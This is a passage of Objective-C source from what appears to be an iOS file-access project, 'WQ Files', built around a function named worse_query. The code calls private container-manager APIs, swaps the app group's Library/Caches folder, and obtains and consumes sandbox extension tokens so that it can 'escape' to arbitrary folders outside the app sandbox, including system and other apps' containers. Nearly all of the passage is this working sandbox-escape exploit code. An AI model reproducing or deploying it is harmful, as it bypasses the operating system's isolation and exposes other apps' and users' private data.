        mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!mgr) return -2;
        create = (cq_create_fn)dlsym(mgr, "container_query_create");
        setClass = (cq_set_u64_fn)dlsym(mgr, "container_query_set_class");
        setGroups = (cq_set_ids_fn)dlsym(mgr, "container_query_set_group_identifiers");
        setFlags = (cq_set_u64_fn)dlsym(mgr, "container_query_operation_set_flags");
        setPart = (cq_set_u64_fn)dlsym(mgr, "container_query_operation_set_part");
        single = (cq_result_fn)dlsym(mgr, "container_query_get_single_result");
        freeQuery = (cq_free_fn)dlsym(mgr, "container_query_free");
        copyToken = (cq_token_fn)dlsym(mgr, "container_copy_sandbox_token");
        consume = (ext_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        resultPath = (co_get_path_fn)dlsym(mgr, "container_object_get_path");
    }
    if (!create || !setClass || !setGroups || !setFlags || !setPart || !single || !freeQuery || !copyToken || !consume) return -2;

    void *query = create();
    if (!query) return -3;
    char *token = NULL;
    @try {
        setClass(query, 7);  // app group container
        xpc_object_t ident = xpc_string_create(group.UTF8String);
        setGroups(query, ident);
        setPart(query, 3);   // Library/Caches
        setFlags(query, altFlags ? 0x0000000800000000ULL : 0x0000008000000000ULL);
        void *result = single(query);
        // Once, for the Log: the container the token is issued for. It must
        // be the folder whose Library/Caches was swapped (LiveContainer, #65).
        static dispatch_once_t logged;
        if (result && resultPath) dispatch_once(&logged, ^{
            const char *p = resultPath(result);
            wq_log(@"grant: token query answers for %s", p && p[0] ? p : "(no path)");
        });
        token = result ? copyToken(result) : NULL;
        // For the Log, the first few times: what the token covers. Its fields
        // after the signature are the extension class, flags, inode and the
        // path it was issued for; the signature (first field) is left out.
        static int described;
        if (token && consumeIt && described < 3) {
            described++;
            NSString *text = @(token) ?: @"";
            NSRange cut = [text rangeOfString:@";"];
            wq_log(@"grant: token (%@ flags) covers: %@", altFlags ? @"other" : @"standard",
                   cut.location == NSNotFound ? @"(unreadable)" : [text substringFromIndex:NSMaxRange(cut)]);
        }
        if (token && covered) {
            NSString *text = @(token) ?: @"";
            NSRange last = [text rangeOfString:@";" options:NSBackwardsSearch];
            if (last.location != NSNotFound) *covered = [text substringFromIndex:NSMaxRange(last)];
        }
        if (!consumeIt) return token ? 0 : (result ? -6 : -5);
        int64_t handle = token ? consume(token) : (result ? -6 : -5);
        return token && handle < 0 ? -7 : handle;
    } @finally {
        if (token) free(token);
        freeQuery(query);
    }
}

// What Library looks like when the Caches swap can't be undone, for the Log:
// the swap marker, the preserved folder and what Caches is now.
static NSString *wq_cache_state(int library)
{
    struct stat st;
    NSString *marker = fstatat(library, WQCacheMarker, &st, AT_SYMLINK_NOFOLLOW) == 0 ? @"present" : @"none";
    NSString *saved = fstatat(library, WQCacheSaved, &st, AT_SYMLINK_NOFOLLOW) == 0
        ? (S_ISDIR(st.st_mode) ? @"folder" : @"not a folder") : @"none";
    NSString *caches;
    if (fstatat(library, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        caches = errno == ENOENT ? @"missing" : wq_errno(errno);
    } else if (S_ISLNK(st.st_mode)) {
        char link[1024];
        ssize_t n = readlinkat(library, "Caches", link, sizeof(link) - 1);
        link[n > 0 ? n : 0] = 0;
        caches = [@"link to " stringByAppendingString:@(link) ?: @"?"];
    } else {
        caches = S_ISDIR(st.st_mode) ? @"folder" : @"not a folder";
    }
    return [NSString stringWithFormat:@"swap marker %@, preserved Caches %@, Caches %@", marker, saved, caches];
}

// Logged in full the first time and whenever the reason or state changes;
// repeats (every token request fails the same way) are only counted.
static void wq_log_recovery_failure(NSString *libraryPath, int error, NSString *state)
{
    static NSString *last;
    static NSUInteger repeats;
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    NSString *line = [NSString stringWithFormat:@"%@ (%@; %@)", libraryPath, wq_errno(error), state];
    [lock lock];
    if (last && [line isEqualToString:last]) {
        repeats++;
        [lock unlock];
        if (repeats % 25 == 0) wq_log(@"token cache recovery still failing (%lu more times)", (unsigned long)repeats);
        return;
    }
    last = line;
    repeats = 0;
    [lock unlock];
    wq_log(@"token cache recovery failed: %@; preserved contents retained. Every folder outside WQ Files is refused until this is repaired: Settings → Reset Access Cache.", line);
}

static int64_t wq_query(NSString *target, BOOL altFlags)
{
    const char *groupStr = worse_query_app_group();
    if (!groupStr) return -1;
    NSString *group = @(groupStr);
    free((void *)groupStr);
    NSFileManager *files = NSFileManager.defaultManager;
    NSString *root = wq_group_root(group);
    if (!root) return -1;
    NSString *libraryPath = [root stringByAppendingPathComponent:@"Library"];
    if (![files createDirectoryAtPath:libraryPath withIntermediateDirectories:YES attributes:nil error:nil]) return -4;
    int library = WQOpenDirectoryNoLinks(libraryPath);
    if (library < 0) return -4;
    int lock = WQOpenRegularAt(library, ".wq-caches-lock", O_RDWR | O_CREAT, 0600);
    if (lock < 0 || flock(lock, LOCK_EX | LOCK_NB) != 0) {
        // A lock that isn't a regular file (a link or folder another app left)
        // never opens: report it like a blocked cache so wq_grant's automatic
        // repair moves it aside (review DR-08). A busy lock is just busy.
        BOOL malformed = lock < 0 && (errno == EINVAL || errno == ELOOP || errno == EISDIR);
        if (malformed) wq_log(@"grant: the access cache lock in the App Group isn't a regular file (%@)", wq_errno(errno));
        if (lock >= 0) close(lock);
        close(library);
        return malformed ? -5 : -4;
    }
    int64_t handle = -4;
    @try {
        // Keep the exact Caches swap point required by worse_query, but preserve
        // its original inode and nested contents. Next acquisition recovers an
        // interrupted swap from the durable marker, before doing another query.
        if (WQCacheSwapBegin(library, target)) handle = wq_query_token(group, altFlags);
        else {
            // Library/Caches isn't in a state a query can start from, e.g. a
            // link another worse_query app sharing the App Group left behind
            // (LiveContainer, issue #65). wq_grant repairs it and asks again.
            handle = -5;
            static NSString *lastState;
            NSString *state = [NSString stringWithFormat:@"%@ (%@)", wq_cache_state(library), wq_errno(errno)];
            if (![state isEqualToString:lastState]) {
                lastState = state;
                wq_log(@"grant: the access cache in the App Group can't start a query: %@", state);
            }
        }
    } @catch (NSException *exception) {
        wq_log(@"token query exception: %@", exception.reason);
        handle = -9;
    } @finally {
        if (!WQCacheSwapRecover(library)) {
            int error = errno;
            wq_log_recovery_failure(libraryPath, error, wq_cache_state(library));
            if (handle >= 0) wq_release_handle(handle);
        // -5 stays: the cache couldn't even start a query, and that is
        // the state wq_grant repairs. -8 would hide it from the repair.
        if (handle != -5) handle = -8;
        }
        close(lock);
        close(library);
    }
    return handle;
}

// Whether the target can now be opened. Only a sandbox denial (EPERM) counts
// as "the token didn't help": EACCES is ordinary file permissions (root-owned
// system containers), which a token never changes.
static BOOL wq_grant_opens(NSString *path)
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

static BOOL wq_system_areas_reachable(void)
{
    // worse_query reaches System Data, the system groups and the App Groups
    // parent only on iOS 27; on iOS 26 it reaches the individual app,
    // extension, daemon and app group containers.
    return NSProcessInfo.processInfo.operatingSystemVersion.majorVersion >= 27;
}

static int64_t wq_grant_for_target(NSString *path)
{
    const char *groupStr = worse_query_app_group();
    if (!groupStr) return -1;
    NSString *group = @(groupStr);
    free((void *)groupStr);
    // iOS 26 needs the alternative query flags; try the likely ones first so
    // a grant costs one query, and the other set only when that fails. A
    // token can also be issued and consumed yet not open the target (seen on
    // 27.0.1 with an AltStore app group): check, and then try the other flags.
    // The set that works is remembered for the rest of the run.
    static int preferAlt = -1;
    BOOL altFirst = preferAlt >= 0 ? (BOOL)preferAlt : !wq_system_areas_reachable();
    int64_t handle = wq_query(path, altFirst);
    // A broken access cache refuses every folder until it is repaired: do
    // what Settings → Reset Access Cache does (nothing is deleted; anything
    // in the way is renamed aside), at most once a minute, and ask again.
    if (handle == -5) {
        static CFAbsoluteTime lastRepair;
        if (CFAbsoluteTimeGetCurrent() - lastRepair > 60) {
            lastRepair = CFAbsoluteTimeGetCurrent();
            NSString *error = nil;
            BOOL repaired = NO;
            {
                NSString *root = wq_group_root(group);
                if (root) {
                    NSString *libraryPath = [root stringByAppendingPathComponent:@"Library"];
                    int library = WQOpenDirectoryNoLinks(libraryPath);
                    if (library >= 0) {
                        NSMutableArray<NSString *> *done = [NSMutableArray new];
                        int lock = WQCacheLockOpenForRepair(library, done);
                        if (lock >= 0 && flock(lock, LOCK_EX | LOCK_NB) == 0) {
                            repaired = WQCacheSwapReset(library, done);
                            int err = errno;
                            close(lock);
                            close(library);
                            wq_log(@"access cache reset in %@: %@%@", libraryPath, done.count ? [done componentsJoinedByString:@", "] : @"nothing to repair",
                                   repaired ? @"" : [@"; FAILED: " stringByAppendingString:wq_errno(err)]);
                        } else {
                            if (lock >= 0) close(lock);
                            close(library);
                        }
                    }
                }
                if (!repaired) error = wq_errno(errno);
            }
            wq_log(@"grant: access cache repaired automatically%@", repaired ? @"" : [@" — FAILED: " stringByAppendingString:error ?: @"?"]);
            if (repaired) handle = wq_query(path, altFirst);
        }
    }
    BOOL usedAlt = altFirst;
    if (handle >= 0 && !wq_grant_opens(path)) {
        static BOOL logged;
        if (!logged) {
            logged = YES;
            wq_log(@"grant: the token for %@ doesn't open it (%@ query flags); trying the other flags", path,
                   altFirst ? @"alternative" : @"standard");
        }
        wq_release_handle(handle);
        handle = -8;
    }
    if (handle < 0 && handle != -1 && handle != -2) {
        int64_t alt = wq_query(path, !altFirst);
        if (alt >= 0 && !wq_grant_opens(path)) {
            wq_release_handle(alt);
            alt = -8;
        }
        if (alt >= 0) {
            handle = alt;
            usedAlt = !altFirst;
        }
    }
    // Decided once, by the first grant that works: some targets refuse to
    // open for their own reasons, and a per-target fallback already covers
    // the rest, so flipping the preference back and forth only costs queries.
    if (handle >= 0 && preferAlt < 0) {
        preferAlt = usedAlt;
        if (usedAlt != !wq_system_areas_reachable())
            wq_log(@"grant: the %@ query flags work on this device", usedAlt ? @"alternative" : @"standard");
    }
    return handle;
}

// So, who's ready for round two? The WQ Files implementation, exactly.
// target: absolute path of the folder to escape to.
// alt_flags: ignored (the WQ Files grant decides the flags).
// create_dir: if true, the target doesn't have to exist.
int64_t worse_query(const char *target, bool alt_flags, bool create_dir)
{
    @autoreleasepool {
        (void)alt_flags;   // the grant flow decides the query flags
        if (!target || !*target) {
            wq_log(@"worse_query: empty target");
            return -255;
        }
        if (target && *target) {
            struct stat st;
            if (lstat(target, &st) != 0) {
                wq_log(@"target lstat failed (%@), errno %d", target, errno);
                if (!create_dir || errno != ENOENT) return -255;
            } else {
                wq_log(@"target exists, mode=%o", (unsigned int)(st.st_mode & 07777));
            }
        }
        int64_t handle = wq_grant_for_target(target ? @(target) : @"");
        wq_log(@"worse_query(%s) -> %lld", target ?: "(null)", (long long)handle);
        return handle;
    }
}

// You should probably call this when you're done
void worse_query_release(int64_t handle)
{
    wq_release_handle(handle);
}